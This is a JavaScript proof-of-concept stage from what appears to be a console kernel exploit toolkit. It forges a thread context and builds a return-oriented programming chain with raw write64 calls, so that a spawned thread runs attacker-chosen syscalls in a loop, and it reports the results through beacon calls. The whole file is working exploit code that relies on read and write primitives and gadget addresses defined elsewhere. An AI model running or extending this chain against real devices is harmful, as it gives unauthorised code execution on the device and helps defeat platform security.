function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

// Child-thread syscall loop: the child repeatedly issues syscall CHILD_SYS
// (default getpid, 20) through the libkernel wrapper and stores each return
// into an arena slot; the parent's chain sleeps 1s beside it; the scheduled
// check reads the slot straight from the arena backing after the pivot.
function poc_run() {
  const targets = native_context.targets;
  const CHILD_SYS = 20;

  const ctx = malloc(0x500);
  const result = malloc(8);
  const tid_slot = malloc(8);
  const ts = malloc(16);
  const stack = malloc(0x200);

  for (let off = 0; off < 0x500; off += 8) write64(ctx + off, 0n);

  write64(ts, 1n);
  write64(ts + 8, 0n);

  const T = stack + 0x100;
  write64(T, targets.pop_rax);
  write64(T + 8, CHILD_SYS);
  write64(T + 0x10, targets.pop_rdi);
  write64(T + 0x18, 0n);
  write64(T + 0x20, targets.pop_rsi);
  write64(T + 0x28, 0n);
  write64(T + 0x30, targets.pop_rdx);
  write64(T + 0x38, 0n);
  write64(T + 0x40, targets.syscall_wrapper);
  write64(T + 0x48, targets.pop_rdi);
  write64(T + 0x50, result);
  write64(T + 0x58, targets.store_rax);
  write64(T + 0x60, targets.pop_rsp);
  write64(T + 0x68, T);

  write64(ctx + 0x108, 0x480n);        // magic
  write32(ctx + 0xd0, 0);              // flags
  write64(ctx + 0x110, 0x10000n);      // type
  write64(ctx + 0xc0, 0x43n);          // CS
  write64(ctx + 0x100, 0x3bn);         // SS
  write64(ctx + 0xe0, targets.pop_rax); // RIP: first pop of the loop
  write64(ctx + 0xf8, T + 8);          // RSP
  write64(ctx + 0x78, 0n);             // RAX (popped by chain)
  write64(ctx + 0x48, 0n);             // RDI

  write64(result, 0n);
  write64(tid_slot, 0xdeaddeadn);

  const plan = [];
  plan.push(poc_syscall(430, [ctx, tid_slot, 0]));  // thr_create
  plan.push(poc_syscall(27, [ts, 0, 0]));           // nanosleep 1s beside the child

  setTimeout(() => {
    try {
      const r = read64(result);
      const tid = read64(tid_slot);
      beacon('CHILD', 'ret=0x' + r.toString(16) + '|tid=0x' + tid.toString(16) +
        (r !== 0n ? '|SYS_LOOP' : '|silent'));
      flush_beacons();
    } catch (e) {
      beacon('CHILD_ERR', String(e));
      flush_beacons();
    }
  }, 2500);

  return plan;
}
